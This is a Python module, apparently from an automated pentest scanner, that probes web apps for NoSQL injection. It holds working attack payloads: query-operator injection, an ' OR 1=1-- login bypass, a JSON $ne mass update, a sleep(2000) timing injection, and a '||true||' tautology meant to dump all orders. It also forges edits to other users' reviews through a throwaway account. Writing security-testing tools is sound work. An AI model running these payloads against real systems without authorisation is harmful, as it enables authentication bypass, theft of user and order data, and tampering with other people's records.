"""Fuzzed NoSQL injection probe: 17 payloads against discovered query endpoints.

Targets MongoDB and CouchDB-style NoSQL backends. Sends operator-injection
payloads as query string values (e.g. `email[$ne]=null`, `email[$gt]=`).
Many Express + Mongoose stacks parse `[$op]=value` into Mongo query
operators because of bodyParser/qs default behavior.

Detection: response status 200 with body shape suggesting authentication
bypass or unrestricted query (returns more rows than baseline, or a
non-error JSON shape on a normally-rejecting endpoint).
"""

from __future__ import annotations

import asyncio
import contextlib
import json
import logging
import re
import secrets
import time
from typing import Any

import aiohttp

from engine.probes import ProbeContext, registry
from engine.probes._safety import fuzz_timeout_s, may_create_accounts
from engine.probes.payloads.library import NOSQL_PAYLOADS, fuzz
from engine.probes.primitives import _session_extras, http_get, http_patch_json, http_post_json, variant_allowed
from engine.probes.recon.crawler import run_crawler
from engine.probes.web._shared import SendClock, crawled_links, credential_for, fresh, linked_params, named_page_params, operator_url, query_templates

logger = logging.getLogger("zidonghua-shentou.probes.web.nosql_fuzz")

ALWAYS_PROBED_TEMPLATES: tuple[str, ...] = (
    "/api/login?email={payload}",
    "/api/auth/login?email={payload}",
    "/rest/user/login?email={payload}",
    "/api/users?email={payload}",
    "/api/Users?email={payload}",
    "/api/users/find?email={payload}",
    "/api/account?id={payload}",
    "/rest/products/reviews?id={payload}",
    "/api/reviews?id={payload}",
)

NOSQL_PATH_HINTS: tuple[str, ...] = (
    "/login",
    "/users",
    "/account",
    "/find",
    "/profile",
    "/auth",
    "/reviews",
    "/products",
)


def _make_detect_fn():
    """Hit conditions for NoSQL injection on a typical 401/200 boundary.

    We assume the baseline (clean param) returns 401 or an empty result.
    Operator injection succeeds when status flips to 200 with a token-shape
    or user-shape body, OR a results array that's much larger than baseline.
    """

    def detect(status: int, _headers: dict[str, str], body: str, baseline: str, _payload: str = "") -> bool:
        if status == 0:
            return False
        # Token-shape: typical login bypass returns a JWT
        if status == 200 and ('"token"' in body or '"authentication"' in body) and '"token"' not in baseline and '"authentication"' not in baseline:
            return True
        # User-shape: response leaks email/role fields
        if status == 200 and ('"email"' in body and '"role"' in body) and not ('"email"' in baseline and '"role"' in baseline):
            return True
        # Body grew significantly with status 200
        return bool(status == 200 and baseline and len(body) >= 3.0 * max(len(baseline), 1))

    return detect


def _candidates(crawl) -> list[str]:
    out: list[str] = []
    seen: set[str] = set()
    for tpl in ALWAYS_PROBED_TEMPLATES:
        if tpl not in seen:
            seen.add(tpl)
            out.append(tpl)

    # The parameters the crawled links have come before guessed names: under the
    # cap below, the names guessed for four pages push out every other page.
    links = crawled_links(crawl)
    for tpl, _ in linked_params(links, NOSQL_PATH_HINTS):
        if tpl not in seen:
            seen.add(tpl)
            out.append(tpl)
    for path in links:
        if not any(h in path.lower() for h in NOSQL_PATH_HINTS):
            continue
        for tpl, _ in query_templates(path, ("email", "username", "id", "user")):
            if tpl not in seen:
                seen.add(tpl)
                out.append(tpl)

    return out[:25]


def _token_cookie_headers(token: str) -> dict[str, str]:
    return {"Authorization": f"Bearer {token}", "Cookie": f"token={token}"}


def _js_sleep_injection_hit(
    *,
    baseline_s: float,
    attack_s: float,
    baseline_status: int,
    attack_status: int,
) -> bool:
    """True when a JS `sleep(ms)` path-id delayed or hung vs a numeric id."""
    if attack_s - baseline_s >= 1.5:
        return True
    return bool(baseline_status == 200 and attack_status == 0 and attack_s >= 1.5)


def _other_author_review(rows: list[Any], email: str) -> dict[str, Any] | None:
    for row in rows:
        if not isinstance(row, dict):
            continue
        author = row.get("author")
        rid = row.get("_id") or row.get("id")
        if author and rid and author != email:
            return row
    return None


def _order_row_count(body: str) -> int:
    try:
        parsed = json.loads(body)
    except (TypeError, ValueError):
        return 0
    rows = parsed.get("data") if isinstance(parsed, dict) else parsed
    return len(rows) if isinstance(rows, list) else 0


def _update_landed(body: str, canary: str) -> bool:
    """True when the answer to an update shows a changed row: our text, or a count or list that is not empty."""
    try:
        parsed = json.loads(body)
    except (TypeError, ValueError):
        parsed = None
    if isinstance(parsed, dict):
        counts = (value for key, value in parsed.items() if key.lower() in ("modified", "modifiedcount", "nmodified", "updated"))
        if any(isinstance(value, (int, list)) and value for value in counts):
            return True
    return canary in body


def _extract_session_token(body: str) -> str | None:
    try:
        parsed = json.loads(body)
    except (TypeError, ValueError):
        return None
    token = (parsed.get("authentication") or {}).get("token") or parsed.get("token")
    if isinstance(token, str) and len(token) > 20:
        return token
    return None


def _emit(target: str, payload: str, evidence: str, url_template: str | None = None) -> dict[str, Any]:
    finding = {
        "title": f"NoSQL injection on {target} via operator payload",
        "severity": "high",
        "category": "injection",
        "target": target,
        "evidence": f"payload={payload[:80]} :: {evidence[:200]}",
        "bug_class": "nosql_injection",
        "remediation": (
            "Reject query parameters containing $-prefixed keys server side. Use a typed Mongo query builder; never spread req.query into a query."
        ),
    }
    template = url_template or ""
    if "{payload}" in template:
        finding["verification_recipe"] = {
            "oracle": "nosql_injection",
            "url_template": template,
            "true_payload": payload,
            "control_payload": "ptai-nosql-control",
        }
    return finding


async def _fuzz_operators(ctx: ProbeContext, url_template: str, detect: Any, headers: dict[str, str] | None) -> list[dict[str, Any]]:
    """Every payload against one parameter, an operator as part of the parameter's name."""
    groups: dict[str, list[str]] = {}
    for payload in NOSQL_PAYLOADS:
        operator, _, value = payload.partition("=") if payload.startswith("[$") else ("", "", payload)
        groups.setdefault(operator, []).append(value)
    plain = url_template.replace("{payload}", "")
    answers = await asyncio.gather(*(
        fuzz(ctx.session, url_template.replace("={payload}", operator + "={payload}"), values, detect, baseline_url=plain, concurrency=1, headers=headers)
        for operator, values in groups.items()
    ))
    return [
        {**row, "payload": f"{operator}={row['payload']}" if operator else row["payload"]}
        for operator, rows in zip(groups, answers, strict=True) for row in rows
    ]


async def _hits_again(ctx: ProbeContext, url_template: str, payload: str, detect: Any, headers: dict[str, str] | None) -> bool:
    """The clean page holds still, the payload hits once more, and an operator no database has does not.

    A page that changes by itself grows now and then. A list that ignores a
    parameter it does not know shows everything for ``email[$ne]`` and for any
    other name.
    """
    plain = url_template.replace("{payload}", "")
    clean = [(await http_get(ctx.session, plain, headers=fresh(headers)))[2] for _ in range(2)]
    if abs(len(clean[0]) - len(clean[1])) > max(20, len(clean[0]) // 20):
        return False

    async def hits(value: str) -> bool:
        status, resp_headers, body = await http_get(ctx.session, operator_url(url_template, value), headers=fresh(headers))
        return bool(detect(status, resp_headers, body, clean[0], value))

    unknown = re.sub(r"\$\w+", "$ptai", payload, count=1)
    return await hits(payload) and (unknown == payload or not await hits(unknown))


@registry.probe(
    name="web.nosql_fuzz",
    bug_class="nosql_injection",
    severity_max="high",
    owasp="A03:2021",
    runtime_budget_s=25.0,
    tags=("anonymous", "high-roi", "fuzzing", "uses-crawler"),
    requires_auth=False,
)
async def probe_nosql_fuzz(ctx: ProbeContext) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    seen_targets: set[str] = set()

    try:
        crawl = await run_crawler(ctx.session, ctx.base, auth_headers=credential_for(ctx) or None)
    except Exception as exc:  # noqa: BLE001
        logger.warning("crawler failed during nosql_fuzz: %s", exc)
        crawl = None

    templates = list(dict.fromkeys([*(tpl for tpl, _ in named_page_params(ctx)), *(_candidates(crawl) if crawl is not None else ALWAYS_PROBED_TEMPLATES)]))
    detect = _make_detect_fn()
    base = ctx.base.rstrip("/")

    with contextlib.suppress(Exception):
        await _forged_review_other_author(ctx, base, findings)

    for path_template in templates:
        url_template = path_template if path_template.startswith(("http://", "https://")) else base + path_template
        target_id = url_template.split("?", 1)[0].rstrip("/")
        if target_id in seen_targets:
            continue
        credential = credential_for(ctx, url_template) or None
        try:
            results = await asyncio.wait_for(
                _fuzz_operators(ctx, url_template, detect, credential),
                timeout=fuzz_timeout_s(10, len(NOSQL_PAYLOADS), _session_extras(ctx.session)),
            )
        except asyncio.TimeoutError:
            logger.warning("nosql_fuzz hit its per-endpoint time limit on %s; that endpoint is untested", target_id)
            continue
        except Exception as exc:  # noqa: BLE001
            logger.debug("fuzz error on %s: %s", target_id, exc)
            continue

        hits = [r for r in results if r.get("hit")]
        if hits and await _hits_again(ctx, url_template, hits[0]["payload"], detect, credential):
            seen_targets.add(target_id)
            best = hits[0]
            findings.append(_emit(target_id, best["payload"], best.get("body_snippet", "")[:200], url_template=url_template))

    # JSON-body operator injection (PATCH/PUT). Query-string fuzz misses
    # APIs that only parse $ne inside a JSON document, not `id[$ne]=`.
    with contextlib.suppress(Exception):
        patch_url = base + "/rest/products/reviews"
        canary = "ptai-nosql-canary"
        headers: dict[str, str] = {}
        try:
            headers.update(credential_for(ctx))
        except Exception:  # noqa: BLE001
            headers = {}
        if "Authorization" not in headers and variant_allowed(ctx.session, "borrowed_session"):
            st, _, login_body = await http_post_json(
                ctx.session,
                base + "/rest/user/login",
                {"email": "' OR 1=1--", "password": "x"},
            )
            if st == 200 and login_body:
                parsed = json.loads(login_body)
                token = (parsed.get("authentication") or {}).get("token") or parsed.get("token")
                if isinstance(token, str) and len(token) > 20:
                    headers.update(_token_cookie_headers(token))
        elif headers.get("Authorization", "").startswith("Bearer "):
            token = headers["Authorization"].split(None, 1)[1]
            headers.setdefault("Cookie", f"token={token}")
        status, body = 0, ""
        if variant_allowed(ctx.session, "foreign_writes"):
            status, _, body = await http_patch_json(
                ctx.session,
                patch_url,
                {"id": {"$ne": -1}, "message": canary},
                headers=headers or None,
            )
        if status == 200 and body and not body.lstrip().startswith("<"):
            body_lc = body.lower()
            # An answer that repeats the operator is our own request back.
            if not ("error" in body_lc and "invalid" in body_lc) and "$ne" not in body and _update_landed(body, canary):
                findings.append(
                    _emit(
                        patch_url,
                        '{"id":{"$ne":-1}}',
                        body[:200],
                    )
                )

    with contextlib.suppress(Exception):
        await _sleep_path_injection(ctx, base, findings)
    with contextlib.suppress(Exception):
        await _track_order_exfil(ctx, base, findings)

    return findings


_SLEEP_TIMEOUT = aiohttp.ClientTimeout(total=12)


async def _sleep_path_injection(ctx: ProbeContext, base: str, findings: list[dict[str, Any]]) -> None:
    """JS `sleep(ms)` in a path id vs a numeric id — NoSQL operator in the route.

    Timed twice: any page is slow once, at its first request or on a busy server.
    """
    baseline_url = base + "/rest/products/1/reviews"
    attack_url = base + "/rest/products/sleep(2000)/reviews"
    headers = credential_for(ctx)

    async def timed(url: str) -> tuple[int, float]:
        clock, started = SendClock(ctx.session), time.monotonic()
        status, _, _ = await http_get(clock, url, headers=fresh(headers), timeout=_SLEEP_TIMEOUT)
        return status, time.monotonic() - (clock.sent or started)

    for _ in range(2):
        b_status, baseline_s = await timed(baseline_url)
        a_status, attack_s = await timed(attack_url)
        if not _js_sleep_injection_hit(baseline_s=baseline_s, attack_s=attack_s, baseline_status=b_status, attack_status=a_status):
            return
    findings.append(
        _emit(
            attack_url,
            "sleep(2000)",
            f"baseline {b_status} in {baseline_s:.2f}s; sleep(2000) {a_status} in {attack_s:.2f}s",
        )
    )


async def _forged_review_other_author(ctx: ProbeContext, base: str, findings: list[dict[str, Any]]) -> None:
    """PATCH a review whose author is not the session user (broken ownership)."""
    if not may_create_accounts() or not variant_allowed(ctx.session, "foreign_writes"):
        return
    email = f"ptai-rev-{secrets.token_hex(3)}@example.com"
    password = "Ptai-1234!Aa"
    await http_post_json(
        ctx.session,
        base + "/api/Users/",
        {"email": email, "password": password, "passwordRepeat": password},
    )
    st, _, login_body = await http_post_json(
        ctx.session,
        base + "/rest/user/login",
        {"email": email, "password": password},
    )
    if st != 200 or not login_body:
        return
    token = _extract_session_token(login_body)
    if not token:
        return
    headers = _token_cookie_headers(token)
    await http_get(ctx.session, base + "/rest/user/whoami", headers=headers)
    other = None
    for pid in range(1, 9):
        st, _, reviews_body = await http_get(ctx.session, base + f"/rest/products/{pid}/reviews")
        if st != 200 or not reviews_body:
            continue
        try:
            payload = json.loads(reviews_body)
        except (TypeError, ValueError):
            continue
        rows = payload.get("data") if isinstance(payload, dict) else payload
        if not isinstance(rows, list):
            continue
        other = _other_author_review(rows, email)
        if other:
            break
    if not other:
        return
    rid = other.get("_id") or other.get("id")
    st, _, body = await http_patch_json(
        ctx.session,
        base + "/rest/products/reviews",
        {"id": rid, "message": "ptai-forged-edit"},
        headers=headers,
    )
    if st != 200 or not body or body.lstrip().startswith("<"):
        return
    if '"modified"' not in body.lower() and '"modified":1' not in body.replace(" ", ""):
        return
    findings.append(
        {
            "title": "Review update accepted for another author's document",
            "severity": "high",
            "category": "access_control",
            "target": base + "/rest/products/reviews",
            "evidence": f"PATCH id={rid} author={other.get('author')} as {email} -> {body[:200]}",
            "bug_class": "idor",
            "remediation": ("Authorize review updates against the authenticated principal. Reject writes where the document author is not the caller."),
        }
    )


async def _track_order_exfil(ctx: ProbeContext, base: str, findings: list[dict[str, Any]]) -> None:
    """JS `$where` id concatenated into a query: `'||true||'` dumps every order."""
    baseline_url = base + "/rest/track-order/ptai-no-such-order"
    attack_url = base + "/rest/track-order/'||true||'"
    headers = credential_for(ctx) or None
    b_status, _, b_body = await http_get(ctx.session, baseline_url, headers=headers)
    a_status, _, a_body = await http_get(ctx.session, attack_url, headers=headers)
    if a_status != 200 or not a_body:
        return
    attack_n = _order_row_count(a_body)
    baseline_n = _order_row_count(b_body or "")
    if attack_n < 2 or attack_n <= baseline_n:
        return
    findings.append(
        _emit(
            attack_url,
            "'||true||'",
            f"baseline {b_status} n={baseline_n}; tautology {a_status} n={attack_n}",
        )
    )
